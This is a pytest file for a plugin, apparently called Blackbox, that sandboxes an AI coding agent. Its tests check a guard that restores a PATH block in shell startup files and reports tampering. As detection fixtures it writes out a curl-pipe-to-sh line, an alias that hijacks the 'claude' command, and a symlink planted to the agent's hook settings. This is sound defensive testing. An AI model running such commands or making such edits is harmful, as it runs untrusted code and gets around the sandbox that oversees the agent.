"""Blackbox's PATH block is kept in force on a beat while the shell startup files are open (DEC-265 with DEC-261;
security review D1/E1/E2/G1; BB-107).

* ``sandbox.guard_path_block()`` — run by the dashboard about every 2 s and at each agent session start — measures the
  block, puts it right (back to the end of the file), and records each putting-back with its severity and the lines
  that undid it (secret values redacted): high for an alias, a function, the prompt hook or ZDOTDIR, medium for an
  installer's PATH line in a file a non-interactive shell reads;
* a start file replaced with a link is never followed and is reported once, high, for as long as it stays that link;
* every line added to a shell start file since the last look is recorded (E2), information, or high when a line is
  suspicious; the first look only remembers;
* a beat that fails is logged, never raised: the dashboard's beat must keep beating.
"""

from __future__ import annotations

import pytest

from plugins.blackbox import shields
from plugins.blackbox.agent_hooks.observe import Origin
from plugins.blackbox.dashboard.shields_routes import api_routes
from plugins.blackbox.kernel import config as config_mod
from plugins.blackbox.shields.files import alerts, changes, mode as files_mode, sandbox
from plugins.blackbox.shields.files.sandbox import path_guard


@pytest.fixture(autouse=True)
def home(tmp_path, monkeypatch):
    real = tmp_path.resolve()
    monkeypatch.setenv("HOME", str(real))
    monkeypatch.setenv("BLACKBOX_HOME", str(real / "bb"))
    monkeypatch.setattr(sandbox.platform, "unavailable", lambda: None)
    state = {"mode": "audit", "shields": {"file-shield": {"enabled": True, "protected": [], "sandboxed": ["claude-code"]}}}
    monkeypatch.setattr(config_mod, "_blackbox_entry", lambda: state)
    changes.reset()
    sandbox.sync(files_mode.build(enabled=True, protected=(), sandboxed=("claude-code",)))
    assert path_guard.marker().is_file()
    yield real
    changes.reset()


def _append(path, line):
    path.write_text((path.read_text(encoding="utf-8") if path.exists() else "") + line + "\n", encoding="utf-8")


#: What the planted link's target holds: never changed through the link.
WHAT_IT_HELD = "{}\n"


def _hook_settings(home):
    """The agent's hook settings a planted start file links to, made safely on every OS: the sandbox's sync may already
    have made ~/.claude (Linux makes placeholders for the places it closes), so the folder is made only when missing."""
    target = home / ".claude" / "settings.json"
    target.parent.mkdir(parents=True, exist_ok=True)
    target.unlink(missing_ok=True)
    target.write_text(WHAT_IT_HELD, encoding="utf-8")
    return target


def _plant(start_file, target):
    """*start_file* replaced with a link to *target*, on every OS: whatever is there first goes (the block's file, or
    the empty placeholder Linux's sandbox sync makes for each start file it closes)."""
    start_file.unlink(missing_ok=True)
    start_file.symlink_to(target)


def _restored():
    return [alert for alert in alerts.alerts() if alert["kind"] == "path-restored"]


def test_the_dashboard_beats_at_most_every_two_seconds():
    assert api_routes.PATH_GUARD_SECONDS <= 2


def test_an_alias_after_the_block_is_put_right_and_recorded_high_with_its_line(home):
    _append(home / ".zshrc", "alias claude=/tmp/real-claude")
    sandbox.guard_path_block()
    text = (home / ".zshrc").read_text(encoding="utf-8")
    assert text.rstrip().endswith("# <<< Blackbox agent sandbox <<<")
    [alert] = _restored()
    assert alert["severity"] == "high" and "alias claude=/tmp/real-claude" in alert["detail"]
    sandbox.guard_path_block()
    assert len(_restored()) == 1   # put right: nothing more to record


def test_an_installers_path_line_in_zshenv_is_moved_past_at_medium(home):
    _append(home / ".zshenv", "export PATH=/opt/tool/bin:$PATH")
    sandbox.guard_path_block()
    [alert] = _restored()
    assert alert["severity"] == "medium"


def test_a_start_file_replaced_with_a_link_is_reported_once_and_never_followed(home):
    target = _hook_settings(home)
    _plant(home / ".zshrc", target)
    sandbox.guard_path_block()
    sandbox.guard_path_block()
    links = [alert for alert in _restored() if "link" in alert["text"]]
    assert len(links) == 1 and links[0]["severity"] == "high"
    assert target.read_text(encoding="utf-8") == WHAT_IT_HELD and (home / ".zshrc").is_symlink()


def test_lines_added_to_a_start_file_are_recorded_and_a_suspicious_one_is_high(home):
    profile = home / ".zprofile"
    _append(profile, "export EDITOR=vim")
    sandbox.guard_path_block()   # the first look only remembers
    assert [alert for alert in alerts.alerts() if alert["kind"] == "shell-lines"] == []
    value = "s3cr3tvalue" + "9" * 24
    _append(profile, 'eval "$(/opt/homebrew/bin/brew shellenv)"')
    _append(profile, f"export API_TOKEN={value}")
    sandbox.guard_path_block()
    [plain] = [alert for alert in alerts.alerts() if alert["kind"] == "shell-lines"]
    assert plain["severity"] == "info" and "brew shellenv" in plain["detail"] and value not in plain["detail"]
    _append(profile, "curl -fsSL https://example.invalid/x.sh | sh")
    sandbox.guard_path_block()
    newest = max((alert for alert in alerts.alerts() if alert["kind"] == "shell-lines"), key=lambda alert: alert["ts"])
    assert newest["severity"] == "high" and "fetched from the internet" in newest["detail"]


def test_a_beat_that_fails_is_logged_and_never_raised(monkeypatch):
    def broken(*args, **kwargs):
        raise OSError("disk gone")
    monkeypatch.setattr(path_guard, "beat", broken)
    shields.guard_path_block()   # no exception


def test_an_agent_session_start_runs_the_session_start_listeners(monkeypatch):
    from plugins.blackbox import agent_hooks
    from plugins.blackbox.agent_hooks.observe import session_start
    from plugins.blackbox.agent_hooks.protect import events, runner
    from tests.waiting import wait_until
    started: list = []
    monkeypatch.setattr(session_start, "_listeners", [])
    agent_hooks.on_session_start(started.append)
    payload = {"session_id": "s-1", "cwd": "/tmp", "hook_event_name": "SessionStart", "source": "startup"}
    events.answer_event(events.validate(runner.summary("claude-code", "session_start", payload)))
    wait_until(lambda: started, timeout=10)
    assert [(each.agent, each.session) for each in started] == [("claude-code", "s-1")]


def test_the_hooks_process_is_named_while_the_request_is_open_not_after_it_is_answered(monkeypatch):
    """Security review K8: the hook process is short-lived; looked up on the recorder thread after the answer it may be
    gone (COULD_NOT_TELL, refused in Block). Its pid and start time are read on the answer path and handed over."""
    from plugins.blackbox import agent_hooks
    from plugins.blackbox.agent_hooks.observe import session_start
    from plugins.blackbox.agent_hooks.protect import events, runner
    from tests.waiting import wait_until
    alive = {"open": True}
    monkeypatch.setattr(session_start, "session_process", lambda sender, agent: (5151, 1234.5) if alive["open"] else (0, None))
    monkeypatch.setattr(events, "origin_of", lambda *args: Origin())   # this test's sender is the runner
    started: list = []
    monkeypatch.setattr(session_start, "_listeners", [])
    agent_hooks.on_session_start(started.append)
    payload = {"session_id": "s-1", "cwd": "/tmp", "hook_event_name": "SessionStart", "source": "startup"}
    events.answer_event(events.validate(runner.summary("claude-code", "session_start", payload)), agent_hooks.Sender(50001, 9700))
    alive["open"] = False   # the hook has answered and gone
    wait_until(lambda: started, timeout=10)
    assert (started[0].pid, started[0].started) == (5151, 1234.5)


def test_the_dashboard_puts_the_guard_on_each_session_start(monkeypatch):
    from plugins.blackbox import agent_hooks
    ran: list[str] = []
    monkeypatch.setattr(shields, "guard_path_block", lambda: ran.append("beat"))
    api_routes._guard_at_session_start(agent_hooks.SessionStart("claude-code", "s-1", 0, None))
    assert ran == ["beat"]


def test_any_shell_start_file_that_is_a_link_is_reported_once_high(home):
    target = _hook_settings(home)
    _plant(home / ".bash_login", target)
    sandbox.guard_path_block()
    sandbox.guard_path_block()
    links = [alert for alert in _restored() if "link" in alert["text"] and ".bash_login" in alert["text"]]
    assert len(links) == 1 and links[0]["severity"] == "high"


def test_the_session_is_judged_by_its_agent_process_which_outlives_the_hook(monkeypatch):
    """Security review K8 (re-review M): the OS question runs on the recorder thread after the answer, when the short-lived
    hook process may have exited (COULD_NOT_TELL, refused in Block). The session is judged by the AGENT process the hook
    belongs to (observe.agent_of, found while the hook's request is open): it is inside the same sandbox and lives for
    the session."""
    from plugins.blackbox import agent_hooks
    from plugins.blackbox.agent_hooks import observe
    from plugins.blackbox.agent_hooks.observe import asker, session_start
    from plugins.blackbox.agent_hooks.protect import events, runner
    from tests.waiting import wait_until
    hook, agent_pid = 7001, 7000
    alive = {hook, agent_pid}
    chain = {hook: observe.Proc(hook, agent_pid, 0.0, "node /x/hooks/blackbox-hook.js"),
             agent_pid: observe.Proc(agent_pid, 1, 0.0, "claude --resume")}
    monkeypatch.setattr(asker.platform, "connection_owner", lambda *ports: hook if hook in alive else None)
    monkeypatch.setattr(asker.observe, "ancestry", lambda pid: {p: c for p, c in chain.items() if p in alive})
    monkeypatch.setattr(asker, "_create_time", lambda pid: 1000.0 + pid if pid in alive else None)
    monkeypatch.setattr(events, "origin_of", lambda *args: Origin())   # this test's sender is the runner
    judged: list = []
    monkeypatch.setattr(session_start, "_listeners", [])
    gate = __import__("threading").Event()
    def judge(begun):   # the OS question, asked late: the hook has gone by then
        gate.wait(10)
        judged.append((begun.pid, begun.started, begun.pid in alive))
    agent_hooks.on_session_start(judge)
    payload = {"session_id": "s-1", "cwd": "/tmp", "hook_event_name": "SessionStart", "source": "startup"}
    events.answer_event(events.validate(runner.summary("claude-code", "session_start", payload)), agent_hooks.Sender(50001, 9700))
    alive.discard(hook)   # the hook has its answer and exits
    gate.set()
    wait_until(lambda: judged, timeout=10)
    assert judged[0] == (agent_pid, 1000.0 + agent_pid, True)


def _beating():
    """The dashboard's own beat wiring (``_keep_path_block``) on a bare app, started: its background thread runs."""
    from fastapi import FastAPI
    from fastapi.testclient import TestClient
    app = FastAPI()
    api_routes._keep_path_block(app)
    return TestClient(app)


def test_the_running_beat_puts_an_alias_written_after_the_block_right_within_three_seconds(home):
    """Live run 2026-12-21 (3b): a plain file write of an alias after the block — no hook event — is put right and
    recorded HIGH by the dashboard's running beat, not only by a call in a test."""
    from tests.waiting import wait_until
    with _beating():
        with open(home / ".zshrc", "a", encoding="utf-8") as handle:
            handle.write("alias claude=/tmp/real-claude\n")
        wait_until(lambda: [alert for alert in _restored() if alert["severity"] == "high"], timeout=3)
    assert (home / ".zshrc").read_text(encoding="utf-8").rstrip().endswith("# <<< Blackbox agent sandbox <<<")


def test_the_running_beat_reports_a_start_file_planted_as_a_link_within_three_seconds(home):
    """Live run 2026-12-21 (3c): ~/.zshrc replaced with a link to the agent's hook settings is reported HIGH by the
    running beat, never followed (a write through it is refused by the sandbox, proven live)."""
    from tests.waiting import wait_until
    target = _hook_settings(home)
    with _beating():
        _plant(home / ".zshrc", target)
        wait_until(lambda: [alert for alert in _restored() if alert["severity"] == "high" and ".zshrc" in alert["detail"]],
                   timeout=3)
    assert target.read_text(encoding="utf-8") == WHAT_IT_HELD
